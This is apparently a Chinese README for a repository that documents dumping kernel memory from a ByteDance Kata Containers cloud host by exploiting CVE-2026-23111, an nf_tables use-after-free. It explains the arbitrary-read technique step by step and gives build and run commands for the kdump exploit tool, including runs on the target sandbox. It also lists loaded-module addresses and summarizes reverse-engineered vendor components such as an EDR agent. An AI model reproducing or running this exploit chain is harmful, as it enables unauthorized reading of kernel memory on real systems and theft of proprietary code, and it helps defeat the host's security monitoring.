# Kata MicroVM Kernel Dump & Component Analysis

本仓库记录一台豆包办公云主机（Kata Containers + KVM 微虚拟机）上的内核内存 dump、目标内核厂商组件分析，以及 `dev_pagemap_lazy` 在主线 Linux 6.6.95 上的移植验证。

## 仓库索引

- [poc/kdump.c](</home/zzx/projects/kata-kernel-dump/poc/kdump.c>)：基于 CVE-2026-23111 的快速任意读 dump 工具（内核全段 + 已加载模块）。
- [target_dump/manifest.txt](</home/zzx/projects/kata-kernel-dump/target_dump/manifest.txt>)：dump 清单——`kimage.full.bin` 的段布局、字节/功能覆盖率、填充区判定与符号表统计。
- [target_dump/modules/MODULES.md](</home/zzx/projects/kata-kernel-dump/target_dump/modules/MODULES.md>)：5 个已加载模块的 `struct module` 地址、5 类段 base/size 与 1,276 条符号的绝对地址。
- [target_dump/analysis/README.md](</home/zzx/projects/kata-kernel-dump/target_dump/analysis/README.md>)：目标内核四个厂商组件（Elkeid、HPVS、fmmap、dev_pagemap_lazy）的分析索引。
- [target_dump/analysis/devpagemap/DEVPAGEMAP_LAZY_PORT.md](</home/zzx/projects/kata-kernel-dump/target_dump/analysis/devpagemap/DEVPAGEMAP_LAZY_PORT.md>)：`dev_pagemap_lazy` 主线移植、QEMU 测试结果与目标收益测算；补丁：[dev_pagemap_lazy_6.6.95.patch](</home/zzx/projects/kata-kernel-dump/dev_pagemap_lazy_6.6.95.patch>)。

> 仓库里的原始数据只有四类：`target_dump/kimage.full.bin`（镜像本体 37.6 MB）、`target_dump/btf_sysfs.bin`（干净 BTF 5.7 MB）、`target_dump/symbols/*.map`、`target_dump/modules/extracted/*`。
> 早期 52 MB 的 `target_dump/direct.bin` 已删除——它的 `.rodata/.data/.bss` 实质是**未读取的 `0xcc` 填充**（与现镜像差异 99.9%），只有 `.text` 可用。

## 1. 目标内核与初始 dump

- 内核：`6.6.95.bck.4-rc6-amd64`（STE-Kernel@ByteDance，2026-11-19 15:10:04 UTC 构建）
- `_text` 静态 `0xffffffff81000000`，运行时 `0xffff87ff81000000` —— **KASLR 已生效**，slide = `-0x7800_0000_0000`（`runtime = static - 0x7800_0000_0000`）
- 通过 CVE-2026-23111（nf_tables catchall UAF）获得任意读原语，最先 dump 出 `.text` 前 4096 字节
- 反汇编验证为 `startup_64` 开头，逐字节正确

### 任意读原理

1. UAF 释放 `struct nft_chain`（120 字节 → kmalloc-128）
2. 用 250 个 table 的 120 字节 userdata 占回该 slab，偏移 88（`chain->name`）写入目标内核地址
3. `GETRULE` dump 时内核对 `chain->name` 解引用，字符串回显到用户态
4. 逐 8 字节拼接，得到任意内核地址内容

初始 `0xffffffff81000000` 反汇编：

```
fc                    cld
0f 01 15 a0 2b 26 03  lgdt   [rip+0x3262ba0]
b8 10 00 00 00        mov    eax,0x10
8e d8                 mov    ds,eax
8e c0                 mov    es,eax
8e d0                 mov    ss,eax
bf 60 1b 26 03        mov    edi,0x3261b60
89 de                 mov    esi,ebx
8b 0d 10 14 34 03     mov    ecx,[rip+0x3341410]
c1 e9 02              shr    ecx,0x2
f3 a5                 rep movs
bc d0 6b 26 03        mov    esp,0x3266bd0
0f 20 e0              mov    rax,cr4
83 c8 20              or     eax,0x20      ; PAE
0f 22 e0              mov    cr4,rax
b9 80 00 00 c0        mov    ecx,0xc0000080
0f 32                 rdmsr
0f ba e8 08           bts    eax,0x8       ; LME
0f 30                 wrmsr
b8 00 00 a1 02        mov    eax,0x2a10000
0f 22 d8              mov    cr3,rax
b8 01 00 00 80        mov    eax,0x80000001
0f 22 c0              mov    cr0,rax       ; PG
```

原始 PoC 复现：

```sh
cd poc
make e61                                   # 编译带扩展的版本
make dump N=16                             # 打印 _text 前 128 字节
make dump-bin N=512                        # 生成 text.bin + text.asm
make dump BASE=0xffffffff81000000 N=4      # 自定义地址与长度
```

`e61` 支持三个环境变量入口：

- `PROBE_ADDR=0x...`：读单个 8 字节
- `SCAN_BASE=0x... SCAN_N=n`：区间扫描，只打印落在内核地址范围内的值
- `DUMP_BASE=0x... DUMP_N=n`：连续 dump，逐 8 字节原样输出

相关文件：

- [poc/EXPLOITATION.md](</home/zzx/projects/kata-kernel-dump/poc/EXPLOITATION.md>)：利用链与 kernel walk/ROP 说明

原始实现每 8 字节读取需要删 250 + 建 250 条 netlink 消息，约 100 ms/8B；4 KiB 约 50 秒，全量 18 MiB 推算约 60 小时。

## 2. 快速 dump：`poc/kdump`

`poc/kdump.c` 使用 128 字节 `msg_msg` 回收 `struct nft_chain`，把 `chain->name` 指向任意地址，再用 `GETRULE` 字符串返回连续读取；默认单流（`NSTREAM=1`）保证 SLUB 槽位稳定复用。

支持自动发现并 dump：内核 `text/rodata/data/bss`（含 `__static_call_text` trampoline 合成、长无 NUL 区域跳过）以及已加载模块的 core 内存类型（`text/data/rodata/ro_after_init`）。不依赖 `CONFIG_KALLSYMS_ALL`：通过 `__ksymtab` 扫描 `iomem_resource` 树获取内核段边界；模块在 `/sys/module/*/sections` 无权限时通过 `m_start` 代码定位 `modules` 链表替代。

本地 QEMU KVM 主线 6.6.95 验证：内核全段 + `testmod.ko` 共约 40 MiB，约 37.5 秒，`manifest.txt` 记录每个段的地址、长度、缺失字节数。

在目标机（`dmesg` 可读、`/proc/kallsyms` 地址被清零）上跑通时另有两个补丁，见 [poc/kdump-flex.patch](</home/zzx/projects/kata-kernel-dump/poc/kdump-flex.patch>)：

- `LAX=1`：允许对未校验区间继续读；代价是**读未映射页会触发 oops 并 SIGKILL 当前进程**（每次 +2 条 oops），所以不能用来盲扫 vmalloc。
- `GAP_SKIP` / `GAP_FILL`：遇到无映射空洞时跳过而非中断，填充字节可选（默认 `0xcc`）。
- 读 `struct module` 这类结构体必须**整块读 0x4c0 字节**：小块读（8/0x20/0x40）会被读原语的污染 bug 影响，字段会串成错误值。

## 3. 完整内核镜像：`target_dump/kimage.full.bin`

`kimage.full.bin` 是当前唯一的内核镜像输入，文件偏移 0 即 `_text`（与已删除的 `direct.bin` 同源同址，偏移可直接互换）。

| 项 | 值 |
|---|---|
| 大小 / 真实总长 | 38,579,200 B（`0x24CAC00`） |
| sha256 | `e26367b3bf3bc20ff7ad560537ec03bff2c68fa7bdf0b1badb00664baf54c65c` |
| 字节覆盖 | 98.0%（有效读至 `0x2400000`） |
| 功能覆盖 | 100%（所有有意义的段都读到真实字节） |

段布局（偏移经符号交叉验证）：

| 段 | 偏移 | 大小 | 判据 |
|---|---|---|---|
| `.text` | `0x0000000` | 16384K | 与旧 dump 的可读部分逐字节一致（差异 129,764 B 全部落在旧 dump 的 `0xcc` 填充里） |
| `.rodata` | `0x1000000` | 9588K | `sys_call_table` @ `+0x290920`，454/454 项符号化 |
| 652K 间隙 | `0x195D400` | 652K | 启动后即被 buddy 复用，是页缓存垃圾 |
| `.data` | `0x1A00000` | 2603K | `_sdata = init_thread_union` 已验；`init_task`/`init_cred` 定位成立 |
| `.bss` | `0x1C8AC00` | 4420K | 边界由 dmesg `bss 4420K` 推得；内容是运行时值 |
| `.init` | `0x20DBC00` | 4028K | 已释放，覆盖到的部分只是垃圾 |

残留 `0xcc` 长游程只有 3 处（2.6KB / 932.3KB / 2040.8KB），全部是 `.text` 尾部的 int3 与对齐填充，不是缺页。缺的 811KB 是镜像尾部已释放的 `.init`，补回来也是垃圾。

配套符号表在 `target_dump/symbols/`：

- `symbols.runtime.map`：60,172 条内核符号（运行时地址）。`KALLSYMS_ALL` 未开，所以**全是函数、数据符号为 0**。
- `ksymtab.map`：9,006 条 `__ksymtab` 导出符号（静态地址），9,004 条与上表逐地址吻合。

## 4. 已加载模块：基址与 1,276 条符号

`/proc/modules` 共 5 个模块，`struct module` 与各段 base/size 全部定位（core 合计与 `/proc/modules` 逐模块精确相等）：

| 模块 | `struct module` | TEXT | DATA | RO | RO_AFTER_INIT | 符号 |
|---|---|---|---|---|---|---|
| elkeid | `0xffff87ffc02d5d00` | `…c02b1000`+128K | `…c02d2000`+32K | `…c02db000`+48K | `…c020c000`+4K | 281 / 285 |
| hpvs_030507 | `0xffff87ffc02820c0` | `…c023e000`+224K | `…c0277000`+112K | `…c0294000`+112K | `…c020a000`+4K | 681 / 681 |
| hpvs_proxy | `0xffff87ffc0226dc0` | `…c0219000`+48K | `…c0226000`+20K | `…c022c000`+40K | — | 284 / 284 |
| virtio_fmmap | `0xffff87ffc0211140` | `…c020f000`+4K | `…c0211000`+4K | `…c0213000`+4K | — | 8 / 8 |
| fmmap | `0xffff87ffc0204300` | `…c0201000`+8K | `…c0204000`+4K | `…c0206000`+4K | `…c0208000`+4K | 22 / 22 |

要点（细节见 [MODULES.md](</home/zzx/projects/kata-kernel-dump/target_dump/modules/MODULES.md>)）：

- 模块自带 `mod_kallsyms`（`mod+0x390`），其中 `Elf64_Sym.st_value` 已是**绝对运行时地址**，不用再做 slide 换算；而同一台机器上 `/proc/kallsyms` 在 `kptr_restrict=0` 下仍是全 0。
- 定位入口是镜像 `.data` 里 24 个"被减过 slide"的模块指针（`0xffffffffc0…`），加回 `0x7800_0000_0000` 即还原；早前"模块区在 `0xffff87ffc0000000`"的结论已推翻（那里只有 56KB 独立 execmem，装不下 823,296 B 的 5 个模块）。
- `modules` 链表头 `0xffff87ff82bb67a0` 是个没有名字的 `.bss` 变量，靠 `fmmap->list.next` 反推。
- 唯一缺口是 elkeid `.init` 段的 4 个函数（`anti_rootkit_init`、`kprobe_hook_init`、`kprobes_init`、`print_event_init`），段已释放，取不到。


```sh
# 编译静态二进制
gcc -O2 -static -w -o poc/kdump poc/kdump.c

# 在目标 sandbox 中运行（输出到自己有权限的目录）
NSTREAM=1 SECTIONS=all OUTDIR=/tmp/kdout ./kdump
```

Marker 自动选择：`/proc/version` 含 `bck.4` / `-amd64` / `Debian` 时使用 [poc/markers_target.h](</home/zzx/projects/kata-kernel-dump/poc/markers_target.h>)（从本仓库目标 `.text` 前 4 KiB dump 生成），否则使用本地 mainline 的 [poc/markers.h](</home/zzx/projects/kata-kernel-dump/poc/markers.h>)；可用 `MARKERS=target|local` 强制指定。未指定 `KBASE` 时自动取 kallsyms 中的 `_text`。

输出目录包含每个段的 `.bin` 以及 `manifest.txt`（格式：`name addr len missing=N file=name.bin`）。

## 5. 目标内核厂商组件分析

详细报告与修复产物见 [target_dump/analysis/README.md](</home/zzx/projects/kata-kernel-dump/target_dump/analysis/README.md>)：

- **Elkeid**：开源 ByteDance Elkeid 的定制版本（EDR/HIDS，663 条字节修复）。
- **HPVS**：内部 FUSE/virtiofs/vduse/PFS 存储虚拟化 + 热升级框架（未发现公开来源）。
- **fmmap / virtio_fmmap**：内部跨进程页映射与自定义 virtio 驱动（18 条字节修复，报告记录了多处安全缺陷）。
- **dev_pagemap_lazy**：内建 FS_DAX/virtio_pmem 懒 vmemmap 扩展（63 条字节修复）。

## 6. `dev_pagemap_lazy` 主线移植

已把目标内建的 `dev_pagemap_lazy` 移植到主线 Linux 6.6.95，补丁为 [dev_pagemap_lazy_6.6.95.patch](</home/zzx/projects/kata-kernel-dump/dev_pagemap_lazy_6.6.95.patch>)。测试方法、结果与收益计算详见 [DEVPAGEMAP_LAZY_PORT.md](</home/zzx/projects/kata-kernel-dump/target_dump/analysis/devpagemap/DEVPAGEMAP_LAZY_PORT.md>)。

核心结果：2 GiB virtio-pmem 上，`virtio_pmem.lazy_pagemap=1` 启动后 MemFree 相对 baseline 增加约 31.9 MiB；读取 64 MiB 文件后仅激活 33/1024 个 subsection，`active_subsections=33`、`active_bytes=69206016`、`failures=0`；卸载与 sysfs unbind 正常。

## 参考

- CVE-2026-23111 公开 PoC：`Knz-source/CVE-2026-23111-POC-noddlenpottato`
- 上游修复点：`net/netfilter/nf_tables_api.c` 的 `nft_map_catchall_activate()` 中 `nft_set_elem_active()` 判定缺少/多余 `!`

## 许可

- 根目录 [LICENSE](</home/zzx/projects/kata-kernel-dump/LICENSE>)（MIT）：本仓库自有的分析报告、文档与脚本。
- [poc/LICENSE](</home/zzx/projects/kata-kernel-dump/poc/LICENSE>)（BSD-3-Clause）：`poc/` 下的原始 PoC 代码，版权归原作者 Lucca Magalhães。
- [dev_pagemap_lazy_6.6.95.patch](</home/zzx/projects/kata-kernel-dump/dev_pagemap_lazy_6.6.95.patch>)：针对 Linux 内核的补丁，按 GPL-2.0-only 提供，许可证全文见 [LICENSES/GPL-2.0-only.txt](</home/zzx/projects/kata-kernel-dump/LICENSES/GPL-2.0-only.txt>)。
